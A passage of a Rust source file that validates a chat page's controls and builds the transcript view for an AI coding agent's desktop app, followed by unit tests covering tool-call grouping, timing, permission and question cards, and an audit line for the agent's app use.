            Ok(Ask::Controls(out))
        }
        _ => Err("not a message the page may send".into()),
    }
}

/// Call `id`'s row, on show, names a file its click opens.
fn filed(view: &View, id: u64) -> bool {
    shown_call(view, id).is_some_and(|call| call.file)
}

/// `[x, y, w, h]`, finite, never negative in size.
fn rect_of(value: &Value) -> Result<[f32; 4], String> {
    let at: Vec<f32> = (0..4).filter_map(|i| value[i].as_f64()).map(|v| v as f32).collect();
    if at.len() != 4 || at.iter().any(|v| !v.is_finite()) || at[2] < 0. || at[3] < 0. {
        return Err("not a rect".into());
    }
    Ok([at[0], at[1], at[2], at[3]])
}

/// The question card's controls, as `askEl` draws them: `chat-ask:<tab>:<row>`, `chat-ask-tab:<n>`.
fn ask_control(ask: &AskView, name: &str) -> bool {
    let at = |prefix: &str| {
        name.strip_prefix(prefix).map(|rest| rest.split(':').map(str::parse::<usize>).collect::<Result<Vec<_>, _>>())
    };
    match name {
        "chat-ask" | "chat-ask-context" | "chat-ask-send" | "chat-ask-decline" => true,
        "ask-other" => ask.rows.last().is_some_and(|row| row.other.is_some()),
        _ if let Some(n) = name.strip_prefix("card-proof:") => {
            n.parse().is_ok_and(|n| ask.proof.as_ref().is_some_and(|proof| proof.opens(n)))
        }
        _ => match (at("chat-ask:"), at("chat-ask-tab:")) {
            (Some(Ok(at)), _) => matches!(at[..], [tab, row] if tab == ask.tab && row < ask.rows.len()),
            (_, Some(Ok(at))) => matches!(at[..], [tab] if !ask.tabs.is_empty() && tab <= ask.tabs.len()),
            _ => false,
        },
    }
}

/// The permission card's controls, as `cardEl` draws them.
fn card_control(card: &CardView, name: &str) -> bool {
    match name {
        "chat-card" | "chat-card-payload" | "chat-allow" | "chat-deny" => true,
        "chat-show-all" => card.cut.is_some(),
        "chat-deny-note" => card.can_note && card.note.is_none(),
        "deny-note" | "chat-deny-send" => card.note.is_some(),
        _ => false,
    }
}

/// An ask of the new-task box's (`kind`), about what `task` shows.
fn box_ask(kind: &str, value: &Value, foot: &Foot, task: &TaskBox) -> Result<Ask, String> {
    match kind {
        "open" if task.idle => Ok(Ask::Open),
        "more" => {
            let mark = value["mark"].as_str().and_then(|m| m.chars().next()).ok_or("no mark")?;
            // + is always there; "+2" while it points at more than the row shows.
            let on = match mark {
                '+' => !task.idle,
                '&' => foot.images.len() + task.chips.len() > BOX_CHIPS,
                mark => task.picks.iter().any(|pick| pick.mark == mark),
            };
            on.then_some(Ask::More(mark)).ok_or_else(|| "no such dropdown".into())
        }
        "over" => {
            let marks = value["marks"].as_array().ok_or("no dropdowns")?;
            let known = |m: &Value| {
                let mark = m.as_str()?.chars().next()?;
                task.picks.iter().any(|pick| pick.mark == mark).then_some(mark)
            };
            let marks: Option<Vec<char>> = marks.iter().take(task.picks.len()).map(known).collect();
            marks.filter(|marks| !marks.is_empty()).map(Ask::Over).ok_or_else(|| "no such dropdown".into())
        }
        "sheet" if !task.idle => Ok(Ask::Sheet),
        "tag" => {
            let key = value["mark"].as_str().ok_or("no mark")?;
            let on = task.caps.iter().any(|(cap, _)| *cap == key && cap.chars().count() == 1);
            key.chars().next().filter(|_| on).map(Ask::Tag).ok_or_else(|| "no such tag".into())
        }
        "switch" if task.goes.is_some() => Ok(Ask::Switch),
        // The machine the user saw: another offered since is not it.
        "there"
            if value["on"]
                .as_str()
                .is_some_and(|on| task.waits.as_ref().is_some_and(|w| w.on.as_deref() == Some(on))) =>
        {
            Ok(Ask::There)
        }
        "now" if task.waits.is_some() => Ok(Ask::Now),
        "chip" => {
            let id = value["id"].as_str().ok_or("no chip")?;
            let on = task.chips.iter().any(|chip| chip.id == id);
            on.then(|| Ask::Chip(id.to_string())).ok_or_else(|| "no such chip".into())
        }
        _ => Err(format!("no {kind} on show")),
    }
}

/// A control of the new-task box's on show, by its native id (`compose_rects`): the field's,
/// its tools, its dropdowns (`picker:<mark>`), the chips' ×.
fn box_control(foot: &Foot, task: &TaskBox, name: &str) -> bool {
    if let Some(mark) = name.strip_prefix("picker:") {
        let more = foot.images.len() + task.chips.len() > BOX_CHIPS;
        return match mark {
            "&" => more,
            "…" => !task.picks.is_empty(),
            _ => mark.chars().count() == 1 && task.picks.iter().any(|pick| mark.starts_with(pick.mark)),
        };
    }
    if let Some(key) = name.strip_prefix("compose:tag:") {
        return task.caps.iter().any(|(cap, _)| *cap == key);
    }
    match name {
        "new-task-box" | "compose-edge" => true,
        "place-box" => task.idle,
        "compose-start" => foot.start.is_some(),
        "compose-call" => task.call.is_some(),
        "compose-attach" | "compose-sheet" | "compose-tags" => !task.idle,
        "compose-comment" => foot.comment,
        "compose-switch" => task.goes.is_some(),
        "compose-now" => task.waits.is_some(),
        "compose-there" => task.waits.as_ref().is_some_and(|waits| waits.on.is_some()),
        _ => task.chips.iter().any(|chip| chip.id == name),
    }
}

/// A `talk:` control the page's composer draws now, by the native id after `talk:`.
fn foot_control(foot: &Foot, name: &str) -> bool {
    let n = |prefix: &str| name.strip_prefix(prefix).and_then(|n| n.parse::<u64>().ok());
    let queue = foot.queue.as_ref();
    let brief = foot.brief.as_ref();
    match name {
        // `chat-latest`: the page draws it while scrolled away from the newest.
        "field" | "composer" | "caret" | "dock" | "chat-latest" => true,
        "marked" => foot.draft.as_ref().is_some_and(|draft| draft.marked.is_some()),
        "heard" => foot.draft.as_ref().is_some_and(|draft| draft.said.is_some()),
        "offer-restart" => foot.offer.is_some_and(|o| o.restart),
        "offer-resume" => foot.offer.is_some_and(|o| o.resume.is_some()),
        "offer-resume-cancel" => foot.offer.is_some_and(|o| o.resuming.is_some()),
        "queue-now" => queue.is_some_and(|q| q.now.is_some()),
        "brief" => brief.is_some(),
        "handoff-toggle" => foot.handoff.is_some(),
        "handoff-continue" => foot.handoff.as_ref().is_some_and(|card| card.open && card.next.is_some()),
        "brief-toggle" => brief.is_some_and(|b| matches!(b.state, BriefState::Ready | BriefState::Stale)),
        "brief-refresh" => {
            brief.is_some_and(|b| (b.open && b.state == BriefState::Ready) || b.state == BriefState::Failed)
        }
        "old-proof" => brief.is_some_and(Brief::folds_old),
        "brief-copy" => brief.is_some_and(|b| b.open && b.state == BriefState::Ready),
        "talk-model" => foot.switch,
        "talk-effort" => foot.effort.is_some(),
        "talk-mode" => foot.mode_switch,
        "talk-comment" => foot.comment,
        "talk-start" => foot.start.is_some(),
        "suggestion" => foot.ghost,
        _ if foot.picks.iter().any(|chip| chip.id == name) => true,
        _ if let Some(id) = n("queue-edit:").or_else(|| n("queue-remove:")) => {
            queue.is_some_and(|q| q.rows.iter().any(|row| row.id == id))
        }
        _ if let Some(n) = n("proof:") => u32::try_from(n).is_ok_and(|n| brief.is_some_and(|b| b.opens(n))),
        _ if let Some(i) = n("brief-link:") => {
            brief.is_some_and(|b| b.open && b.links.get(i as usize).is_some_and(|l| l.linked))
        }
        _ if let Some(i) = n("suggest:") => (i as usize) < foot.chips.len(),
        _ if let Some(i) = n("mention:") => foot.mention.as_ref().is_some_and(|list| (i as usize) < list.rows.len()),
        _ => false,
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::transcript::{Event, Text, Turn};
    use serde_json::json;

    fn start(id: &str, tool: &str, input: Value, parent: Option<&str>) -> Event {
        Event::ToolStart {
            id: id.into(),
            parent: parent.map(str::to_string),
            tool: tool.into(),
            station: crate::activity::Station::Shell,
            label: tool.into(),
            detail: Text::new(&input.to_string()),
            diff: crate::diff::claude(tool, &input),
            gist: gist::claude(tool, &input),
        }
    }

    fn end(id: &str, failed: bool) -> Event {
        Event::ToolEnd { id: id.into(), failed, output: Some(Text::new("printed")) }
    }

    #[test]
    fn a_kept_page_reads_and_reports_but_only_the_shown_one_acts() {
        let reach = |ask: Ask| ask.reach();
        for told in [Ask::Ready, Ask::Selection(true), Ask::Drew(3), Ask::Frame, Ask::Controls(vec![])] {
            assert_eq!(reach(told.clone()), Reach::Told, "{told:?}");
        }
        let link = Ask::Link { id: 1, n: 0, rev: 2, cmd: false, menu: false };
        let asked = Ask::QuestionLink {
            card: CardId { of: Subject::Task(1), run: 0, ticket: 1 },
            tab: 0,
            n: 0,
            cmd: false,
            menu: true,
        };
        for read in [Ask::Group(1), Ask::Row(2), link, asked, Ask::DiffPath { id: 1, file: 0, cmd: true }] {
            assert_eq!(reach(read.clone()), Reach::Read, "{read:?}");
        }
        let press = Ask::Press { at: 0, count: 1, shift: false };
        for act in [press, Ask::QueueNow, Ask::Keys, Ask::Head("talk-done".into()), Ask::Offer("offer-restart")] {
            assert_eq!(reach(act.clone()), Reach::Act, "{act:?}");
        }
    }

    /// Prose, two calls (a run: one group), prose, one call alone.
    fn transcript() -> Transcript {
        let mut t = Transcript::default();
        let events = [
            Event::Text { text: Text::new("Looking.") },
            start("a", "Bash", json!({"command": "ls", "description": "List it"}), None),
            end("a", false),
            start("b", "Edit", json!({"file_path": "/r/src/a.rs", "old_string": "x", "new_string": "y\nz"}), None),
            end("b", true),
            Event::Text { text: Text::new("Done.") },
            start("c", "Grep", json!({"pattern": "fn", "path": "/r/src"}), None),
        ];
        for event in events {
            t.fold(event, 1);
        }
        t
    }

    fn look<'a>(group: &'a dyn Fn(u64) -> bool, row: &'a dyn Fn(u64) -> bool) -> Look<'a> {
        Look {
            group_open: group,
            row_open: row,
            drilled: None,
            repo: Some("/r"),
            place: Some("r"),
            elsewhere: false,
            now: 61_000,
            calm: false,
            still: false,
            activity: true,
            audited: false,
            win: None,
            away: None,
        }
    }

    fn kinds(view: &View) -> Vec<&'static str> {
        view.rows
            .iter()
            .map(|row| match row {
                Row::You { .. } => "you",
                Row::Message(_) => "message",
                Row::Say { .. } => "say",
                Row::Group { .. } => "group",
                Row::Call(_) => "call",
                Row::Note { .. } => "note",
                Row::Activity { .. } => "activity",
                Row::Notice { .. } => "notice",
                Row::Uses { .. } => "uses",
                Row::Acted { .. } => "acted",
                Row::Denied { .. } => "denied",
                Row::Answer { .. } => "answer",
                Row::Board { .. } => "board",
                Row::Rule { .. } => "rule",
            })
            .collect()
    }

    /// A question declined is an answered card: it takes the last answer's mark, as the others do.
    #[test]
    fn a_declined_question_is_an_answer_with_its_mark() {
        let shut = |_: u64| false;
        let mut t = Transcript::default();
        t.started(false);
        t.fold(Event::TurnStarted, 0);
        let mut card = permission(1, "{}");
        if let Event::Permission { questions, .. } = &mut card {
            questions.push(crate::ask::tests::question(2, false));
        }
        t.fold(card, 1);
        t.answer(false, 2);
        let id = t.items().last().unwrap().id;
        let mark = WinMark { level: 2, count: Some((2, 3)), fresh: true };
        let shown = view(&t, &Look { win: Some((id, mark)), ..look(&shut, &shut) });
        let marked = shown.rows.iter().filter_map(|row| match row {
            Row::Answer { id, verdict, win: Some(win), .. } => Some((*id, *verdict, *win)),
            _ => None,
        });
        assert_eq!(marked.collect::<Vec<_>>(), [(id, Verdict::Declined, mark)]);
    }

    /// The last push's rows, around the transcript as of now, are its view made again: a key's
    /// push keeps them; the thinking line's clock still moves.
    #[test]
    fn the_last_rows_around_the_transcript_are_its_view() {
        let (closed, open) = (|_: u64| false, |_: u64| true);
        let mut t = transcript();
        t.turn = Some(Turn { since: 1_000, from: 0, tool: Some("Grep".into()), tokens: None });
        for look in [look(&closed, &closed), look(&open, &open)] {
            let rows = rows(&t, &look);
            assert_eq!(around(&t, &look, rows.clone()), view(&t, &look));
            let later = Look { now: look.now + 5_000, ..look };
            let kept = around(&t, &later, rows);
            assert_eq!(kept.working, view(&t, &later).working);
            assert_eq!(kept.working.map(|w| w.elapsed_ms), Some(65_000));
        }
    }

    /// A message's images ride on its row for the shell to draw; the page's JSON never names them.
    #[test]
    fn a_messages_images_are_on_its_row_never_in_its_json() {
        let mut t = Transcript::default();
        let image = crate::tasks::Pasted::new("00000000000000ab", "png").expect("a name");
        t.send_with("look", vec![image.clone()], 1);
        let view = view(&t, &look(&|_| false, &|_| false));
        assert!(matches!(&view.rows[..], [Row::You { images, .. }] if *images == [Picture::Pasted(image.clone())]));
        assert!(!serde_json::to_string(&view.rows[0]).unwrap_or_default().contains(image.id()));
        // Its click names it by place: one past its images is none.
        let id = t.items().map(|item| item.id).next().unwrap_or_default();
        let click =
            |n: u64| ask(&json!({"t": "picture", "id": id, "n": n, "rev": 9, "key": "1"}).to_string(), &view, "1");
        assert_eq!(click(0), Ok(Ask::Picture { id, n: 0, cmd: false }));
        assert!(click(1).is_err());
        // Its thumbnail is a control the page may report, with the composer's.
        let rects = |name: String| json!({"t": "controls", "key": "1", "rects": [[name, 0, 0, 10, 10]]}).to_string();
        assert!(matches!(ask(&rects(format!("chat-image:1:{id}:0")), &view, "1"), Ok(Ask::Controls(_))));
        assert!(ask(&rects(format!("chat-image:1:{id}:1")), &view, "1").is_err());
    }

    /// A task filed from a capture shows it under its first message alone: as sent, and as read back
    /// from its session file, where the message names its brief. A later message that names the
    /// brief, or the line sent again at a handover, has none.
    #[test]
    fn a_tasks_captures_are_under_its_first_message() {
        let mut m = crate::model::Model::default();
        m.update(crate::model::Action::TaskAdd {
            title: "simplify it".into(),
            priority: 3,
            state: crate::tasks::State::Running,
            tab: None,
            assign: Default::default(),
        });
        let id = m.tasks.all().next().expect("filed").id;
        let subject = crate::talk::Subject::Task(id);
        let dir = format!("{id}-k3f9a2c41b7d");
        let brief = format!("/m/{dir}/brief.md");
        let asked = crate::agents::prompt("simplify it", None, Some(&brief), &[]);
        let again = format!("read {brief} again");
        let shown = |m: &crate::model::Model, said: &[&str]| {
            let mut t = Transcript::default();
            said.iter().for_each(|said| t.send_with(said, vec![], 1));
            let captured = captured(m, &subject, &t);
            t.items().map(|item| pictures(item, captured.as_ref()).len()).collect::<Vec<_>>()
        };
        assert_eq!(shown(&m, &["simplify it"]), [0], "nothing was captured");
        m.tasks.attach(id, vec![format!("{dir}/1.json"), format!("{dir}/2.json")]);
        assert_eq!(shown(&m, &["simplify it", &again, "simplify it"]), [2, 0, 0]);
        assert_eq!(shown(&m, &[&asked, &again]), [2, 0]);
        assert_eq!(shown(&m, &[&again]), [0]);
    }

    /// A task's uses of a pane in a row are one row of the page, by its first one's id.
    #[test]
    fn a_run_of_uses_of_a_pane_is_one_row() {
        use crate::agent_mode::AppUse;
        let mut t = transcript();
        for what in [AppUse::Click, AppUse::Click, AppUse::Read] {
            let used = Notice::AppUsed {
                what,
                app: crate::agent_mode::WEB_PAGE.into(),
                pane: 3,
                refused: None,
                at: 1,
                picture: None,
            };
            t.app_used(used, "used", false, 1);
        }
        let first = t.items().nth_back(2).map(|item| item.id);
        let view = view(&t, &look(&|_| false, &|_| false));
        assert_eq!(kinds(&view), ["say", "group", "say", "call", "uses"]);
        let Some(Row::Uses { id, pane: 3, steps, .. }) = view.rows.last() else { panic!() };
        assert_eq!(*steps, [("Clicked ×2".to_string(), true, None), ("Read".to_string(), false, None)]);
        assert_eq!(Some(*id), first);
    }

    /// A use of a desktop window opens in the audit, and its turn ends in a line that does, while one is kept.
    #[test]
    fn what_a_turn_did_in_the_desktop_is_a_line_at_its_end() {
        use crate::agent_mode::{AppUse, NO_PANE};
        let use_of = |t: &mut Transcript, what, app: &str, pane, refused: Option<&str>| {
            let used = Notice::AppUsed {
                what,
                app: app.into(),
                pane,
                refused: refused.map(str::to_string),
                at: 1,
                picture: None,
            };
            t.app_used(used, "used", refused.is_some(), 1);
        };
        let mut t = Transcript::default();
        t.send("go", 0);
        t.fold(Event::TurnStarted, 1);
        use_of(&mut t, AppUse::Read, "Studio", NO_PANE, None);
        use_of(&mut t, AppUse::Press, "Studio", NO_PANE, None);
        use_of(&mut t, AppUse::Press, "Studio", NO_PANE, None);
        // A pane's is in no audit.
        use_of(&mut t, AppUse::Click, "Mail", 3, None);
        let shut = |_: u64| false;
        let seen = Look { audited: true, ..look(&shut, &shut) };
        assert_eq!(kinds(&view(&t, &seen)), ["you", "uses", "uses"], "its turn goes on");
        t.fold(Event::TurnFinished { outcome: crate::transcript::Outcome::Completed }, 2);
        t.send("again", 3);
        use_of(&mut t, AppUse::Read, "Studio", NO_PANE, None);
        t.fold(Event::TurnFinished { outcome: crate::transcript::Outcome::Completed }, 4);
        t.send("and again", 4);
        // Into its turn: one line still.
        use_of(&mut t, AppUse::Press, "Studio", NO_PANE, None);
        t.send("and this", 5);
        use_of(&mut t, AppUse::Press, "Notes", NO_PANE, None);
        use_of(&mut t, AppUse::Press, "Studio", NO_PANE, Some("covered"));
        t.fold(Event::TurnFinished { outcome: crate::transcript::Outcome::Completed }, 5);
        let v = view(&t, &seen);
        assert_eq!(
            kinds(&v),
            ["you", "uses", "uses", "acted", "you", "uses", "you", "uses", "you", "uses", "uses", "acted"],
            "none for a turn that only read"
        );
        let said: Vec<_> = (v.rows.iter())
            .filter_map(|row| match row {
                Row::Acted { opens, said, .. } => Some((*opens, said.as_str())),
                _ => None,
            })
            .collect();
        let ids: Vec<u64> = t.items().map(|item| item.id).collect();
        assert_eq!(said, [(ids[2], "Studio · 2 acts"), (ids[8], "2 apps · 2 acts, 1 refused")]);
        let Row::Uses { steps, .. } = &v.rows[1] else { panic!() };
        let opens: Vec<_> = steps.iter().map(|(.., opens)| *opens).collect();
        assert_eq!(opens, [Some(ids[1]), Some(ids[2])]);
        let click = |id, v: &View| ask(&json!({"t": "step", "id": id, "rev": 99, "key": "1"}).to_string(), v, "1");
        assert_eq!(click(ids[1], &v), Ok(Ask::Step(ids[1])));
        assert!(click(ids[3], &v).is_err() && click(ids[4], &v).is_err(), "the second of a run, a pane's");
        let gone = view(&t, &look(&shut, &shut));
        assert!(!kinds(&gone).contains(&"acted") && click(ids[1], &gone).is_err(), "no audit");
        // Deleted, then used again: only what came after opens.
        t.uses_forgotten();
        use_of(&mut t, AppUse::Press, "Studio", NO_PANE, None);
        let v = view(&t, &seen);
        let last = t.items().last().map(|item| item.id);
        assert!(click(ids[1], &v).is_err() && last.is_some_and(|id| click(id, &v) == Ok(Ask::Step(id))));
        let lines: Vec<_> = v.rows.iter().filter(|row| matches!(row, Row::Acted { .. })).collect();
        assert!(matches!(lines[..], [Row::Acted { said, .. }] if said == "Studio · 1 act"), "{lines:?}");
    }

    /// A look's picture is clicked by its own entry; the page's JSON never names it.
    #[test]
    fn a_looks_picture_is_on_the_uses_row_by_its_own_entry() {
        use crate::agent_mode::AppUse;
        let mut t = Transcript::default();
        for (what, at) in [(AppUse::Read, 1), (AppUse::Look, 2)] {
            let used = Notice::AppUsed { what, app: "Mail".into(), pane: 3, refused: None, at, picture: None };
            t.app_used(used, "used", false, at);
        }
        let image = crate::tasks::Pasted::new("00000000000000ab", "png").expect("a name");
        assert!(t.pictured(3, 2, image.clone()));
        let view = view(&t, &look(&|_| false, &|_| false));
        let rows = serde_json::to_string(&view.rows).unwrap_or_default();
        assert!(!rows.contains(image.id()) && rows.contains(r#""said":"Looked""#), "{rows}");
        let ids: Vec<u64> = t.items().map(|item| item.id).collect();
        let click =
            |id, n| ask(&json!({"t": "picture", "id": id, "n": n, "rev": 9, "key": "1"}).to_string(), &view, "1");
        assert_eq!(click(ids[1], 0), Ok(Ask::Picture { id: ids[1], n: 0, cmd: false }));
        assert!(click(ids[0], 0).is_err() && click(ids[1], 1).is_err());
    }

    #[test]
    fn a_run_of_calls_is_one_closed_group_and_a_lone_call_a_row() {
        let t = transcript();
        let view = view(&t, &look(&|_| false, &|_| false));
        assert_eq!(kinds(&view), ["say", "group", "say", "call"]);
        let Row::Group { title, count, done, failed, running, open, calls, .. } = &view.rows[1] else { panic!() };
        assert_eq!(
            (title.as_deref(), *count, *done, *failed, *running, *open),
            (Some("List it"), 2, 1, 1, false, false),
            "\"Looking.\" is drawn just above: its first call's description"
        );
        // Its rows ride along, closed, for the page to open at the click; a click on one is refused.
        assert_eq!(calls.len(), 2);
        assert!(calls.iter().all(|call| !call.open && call.input.is_none() && call.output.is_none()));
        let Row::Call(lone) = &view.rows[3] else { panic!() };
        assert_eq!((lone.icon, lone.state, lone.words.as_str()), (Icon::Search, Call::Running, "fn in src"));
    }

    /// What the runner did splits no run of calls: one closed row, last of its turn; off, none.
    #[test]
    fn what_the_runner_did_is_one_row_at_its_turns_end() {
        let did = || Event::Did { what: "Git state changed".into() };
        let bash = |id: &str| [start(id, "Bash", json!({"command": "ls"}), None), end(id, false)];
        let mut t = Transcript::default();
        t.send("go", 0);
        for event in [&bash("a")[..], &[did(), did()], &bash("b"), &[Event::Hook]].concat() {
            t.fold(event, 1);
        }
        t.send("again", 2);
        t.fold(did(), 3);
        let opened = t.did()[0].id;
        let (open, shut) = (move |id: u64| id == opened, |_: u64| false);
        let seen = look(&open, &shut);
        let v = view(&t, &seen);
        assert_eq!(kinds(&v), ["you", "group", "activity", "you", "activity"]);
        let Row::Activity { id, count: 3, open: true, did, .. } = &v.rows[2] else { panic!("{:?}", v.rows[2]) };
        assert_eq!(did[..], ["Git state changed × 2", "Hook ran"]);
        assert!(matches!(&v.rows[4], Row::Activity { count: 1, open: false, .. }));
        let click = json!({"t": "group", "id": id, "rev": v.revision, "key": "1"}).to_string();
        assert_eq!(ask(&click, &v, "1"), Ok(Ask::Group(*id)));
        assert_eq!(kinds(&view(&t, &Look { activity: false, ..seen })), ["you", "group", "you"]);
    }

    #[test]
    fn a_memory_save_is_its_own_quiet_row_its_words_shown_open() {
        let mut t = Transcript::default();
        let note = json!({"note": "tests run with --locked", "key": "tests", "scope": "repo"});
        let events = [
            start("a", "Bash", json!({"command": "ls"}), None),
            end("a", false),
            start("m", crate::memory::TOOL, note, None),
            end("m", false),
            start("b", "Bash", json!({"command": "pwd"}), None),
            end("b", false),
        ];
        for event in events {
            t.fold(event, 1);
        }
        // Never folded into a run of calls: a row of its own, the repository's name, no words.
        let view = view(&t, &look(&|_| false, &|_| false));
        assert_eq!(kinds(&view), ["call", "call", "call"]);
        let Row::Call(saved) = &view.rows[1] else { panic!() };
        assert_eq!(
            (saved.words.as_str(), saved.code.as_deref(), saved.input.as_deref()),
            ("Remembered · r", None, None)
        );
        // Opened: the note's words.
        let view = super::view(&t, &look(&|_| false, &|_| true));
        let Row::Call(saved) = &view.rows[1] else { panic!() };
        assert_eq!(saved.input.as_deref(), Some("tests run with --locked"));
    }

    #[test]
    fn calls_and_groups_say_how_long_they_took_and_a_still_clock_says_nothing() {
        let mut t = Transcript::default();
        t.fold(start("a", "Bash", json!({"command": "ls"}), None), 1_000);
        t.fold(end("a", false), 3_000);
        t.fold(start("b", "Bash", json!({"command": "pwd"}), None), 4_000);
        let first = t.items().next().map(|item| item.id).unwrap();
        let opened = |id| id == first;
        let times = |t: &Transcript, still| {
            let look = Look { still, ..look(&opened, &|_| false) };
            let Row::Group { time, calls, .. } = &view(t, &look).rows[0] else { panic!() };
            (time.clone(), calls.iter().map(|call| call.time.clone()).collect::<Vec<_>>())
        };
        // Running: its clock, the group's time to now (61s).
        assert_eq!(times(&t, false), (Some("1m 00s".into()), vec![Some("2s".into()), Some("0:57".into())]));
        // Still: the ended call keeps its time, the running one and the group show none.
        assert_eq!(times(&t, true), (None, vec![Some("2s".into()), None]));
        t.fold(end("b", false), 9_000);
        assert_eq!(times(&t, true), (Some("8s".into()), vec![Some("2s".into()), Some("5s".into())]));
    }

    #[test]
    fn an_opened_group_has_its_rows_each_with_its_icon_words_and_counts() {
        let t = transcript();
        let first = t.items().nth(1).map(|item| item.id).unwrap();
        let view = view(&t, &look(&|id| id == first, &|_| false));
        let Row::Group { open: true, calls, .. } = &view.rows[1] else { panic!("{:?}", view.rows[1]) };
        let shell = &calls[0];
        assert_eq!((shell.icon, shell.words.as_str(), shell.code.as_deref()), (Icon::Shell, "List it", Some("ls")));
        let edit = &calls[1];
        assert_eq!((edit.icon, edit.state, edit.added, edit.removed), (Icon::Edit, Call::Failed, 2, 1));
        assert_eq!(edit.words, "src/a.rs");
        assert!(edit.file, "its path opens it");
        let far = super::view(&t, &Look { elsewhere: true, ..look(&|id| id == first, &|_| false) });
        let Row::Group { calls: far, .. } = &far.rows[1] else { panic!("{:?}", far.rows[1]) };
        assert!(far.iter().all(|call| !call.file), "a worker's file is not this Mac's");
        assert!(calls.iter().all(|call| !call.open && call.input.is_none()), "closed rows carry no body");
    }

    #[test]
    fn an_opened_command_row_carries_the_command_and_what_it_printed() {
        let t = transcript();
        let ids: Vec<u64> = t.items().map(|item| item.id).collect();
        let (first, shell) = (ids[1], ids[1]);
        let view = view(&t, &look(&|id| id == first, &|id| id == shell));
        let Row::Group { calls, .. } = &view.rows[1] else { panic!() };
        assert_eq!((calls[0].input.as_deref(), calls[0].output.as_deref()), (Some("ls"), Some("printed")));
    }

    /// While idle, the view says when the last message came, a file's by its record; never while
    /// a turn or a call runs, or before any message.
    #[test]
    fn an_idle_view_says_when_the_last_message_came() {
        let never = |_: u64| false;
        assert_eq!(view(&Transcript::default(), &look(&never, &never)).said, None);
        let mut t = transcript();
        // Its last call still runs (a watched session has no turn): busy.
        assert_eq!(view(&t, &look(&never, &never)).said, None);
        t.fold(end("c", false), 1);
        assert_eq!(view(&t, &look(&never, &never)).said, Some(1));
        t.fold(Event::Recorded { at: 7_000 }, 50);
        t.fold(Event::UserText { text: Text::new("made-up"), images: Vec::new() }, 50);
        assert_eq!(view(&t, &look(&never, &never)).said, Some(7_000));
        // A slash command typed in the session's terminal is a message too.
        t.fold(Event::Recorded { at: 8_000 }, 60);
        t.fold(Event::MessageElsewhere, 60);
        assert_eq!(view(&t, &look(&never, &never)).said, Some(8_000));
        t.send("made-up words", 9_000);
        assert_eq!(view(&t, &look(&never, &never)).said, None);
        t.turn = None;
        assert_eq!(view(&t, &look(&never, &never)).said, Some(9_000));
    }

    #[test]
    fn the_working_line_is_the_turns_label_and_how_long_it_ran() {
        let mut t = transcript();
        t.turn = Some(Turn { since: 1_000, from: 0, tool: None, tokens: None });
        let view = view(&t, &look(&|_| false, &|_| false));
        let working = view.working.expect("a turn runs");
        assert_eq!((working.elapsed_ms, working.tokens), (60_000, None));
        assert!(crate::working::VERBS.contains(&working.label.as_str()));
        t.turn = Some(Turn { since: 1_000, from: 0, tool: Some("cargo test".into()), tokens: Some(2_150) });
        let view = super::view(&t, &look(&|_| false, &|_| false));
        let working = view.working.map(|w| (w.label, w.tokens));
        assert_eq!(working, Some(("Working · cargo test".into(), Some("↓ 2.1k tokens".into()))));
    }

    /// A turn over with a background task running is not at rest: the line says what it waits on,
    /// in place of how long ago it spoke, until the last one ends.
    #[test]
    fn a_turn_over_with_a_background_task_running_says_what_it_waits_on() {
        let subtask = |id: &str, words: &str| Event::Subtask { id: Some(id.into()), description: Text::new(words) };
        let ended = |id: &str| Event::SubtaskEnded {
            id: Some(id.into()),
            status: Status::Completed,
            summary: Text::new("done"),
        };
        let never = |_| false;
        let shown = |t: &Transcript| {
            let view = view(t, &look(&never, &never));
            (view.working.map(|w| (w.label, w.elapsed_ms, w.waits)), view.said.is_some())
        };
        let mut t = transcript();
        t.started(false);
        t.fold(Event::TurnStarted, 1_000);
        t.fold(subtask("a", "Review\nthe branch"), 11_000);
        t.fold(subtask("b", "Smoke run"), 21_000);
        assert!(shown(&t).0.is_some_and(|(_, _, waits)| !waits), "its turn's line");
        t.fold(Event::TurnFinished { outcome: transcript::Outcome::Completed }, 31_000);
        assert_eq!(shown(&t), (Some(("Waiting on 2 tasks · Smoke run".into(), 40_000, true)), false));
        t.fold(ended("b"), 41_000);
        assert_eq!(shown(&t), (Some(("Waiting · Review the branch".into(), 50_000, true)), false));
        let mut drilled = look(&never, &never);
        drilled.drilled = Some("a");
        assert_eq!(view(&t, &drilled).working, None, "a sub-agent's view does not say its parent's wait");
        t.fold(ended("a"), 51_000);
        assert_eq!(shown(&t), (None, true));
    }

    /// An agent asleep: when it wakes and why, in place of how long ago it spoke; Wake now is offered
    /// only then.
    #[test]
    fn a_sleeping_agents_line_says_when_it_wakes_and_why() {
        let mut t = transcript();
        t.started(false);
        t.fold(Event::TurnStarted, 1_000);
        let wakes = |at| Event::Wakes { slot: "wakeup".into(), at, reason: Text::new("checking\nthe CI run") };
        t.fold(wakes(500_000), 2_000);
        t.fold(wakes(900_000), 2_000);
        t.fold(Event::TurnFinished { outcome: transcript::Outcome::Completed }, 3_000);
        let never = |_| false;
        let shown = |t: &Transcript| view(t, &look(&never, &never));
        let asleep = shown(&t);
        let line = asleep.working.as_ref().map(|w| (w.label.as_str(), w.wakes, w.waits));
        assert_eq!((line, asleep.said), (Some(("checking the CI run", Some(900_000), false)), None), "the last set");
        let mut drilled = look(&never, &never);
        drilled.drilled = Some("a");
        assert_eq!(view(&t, &drilled).working, None);
        t.fold(Event::WakeOver { slot: Some("wakeup".into()) }, 4_000);
        assert!(shown(&t).working.is_none() && shown(&t).said.is_some());
    }

    #[test]
    fn a_sub_agents_view_is_its_own_calls_alone() {
        let mut t = Transcript::default();
        t.fold(start("a", "Agent", json!({"description": "Find it", "prompt": "p"}), None), 1);
        t.fold(start("s", "Read", json!({"file_path": "/r/x"}), Some("a")), 1);
        t.fold(start("u", "Read", json!({"file_path": "/r/y"}), Some("a")), 1);
        let mut l = look(&|_| false, &|_| false);
        l.drilled = Some("a");
        let view = view(&t, &l);
        let Row::Call(call) = &view.rows[0] else { panic!() };
        assert_eq!((view.rows.len(), call.sub, call.icon), (2, true, Icon::Read));
        assert!(matches!(view.rows[1], Row::Call(_)), "rows, no group");
    }

    #[test]
    fn the_page_asks_of_a_dispatchers_ask_only_what_it_shows() {
        let block = |id: u64, ask: Option<u64>| {
            let board = crate::board::Board {
                what: Vec::new(),
                meta: String::new(),
                time: String::new(),
                steps: Vec::new(),
                posts: Vec::new(),
                lines: vec![crate::board::Line::default(); 2],
                held: ask.map(|ask| crate::board::Held { ask, task: 2 }),
                note: None,
            };
            Row::Board { id, open: true, board }
        };
        let asked = |view: &View, id: u64, act: &str| {
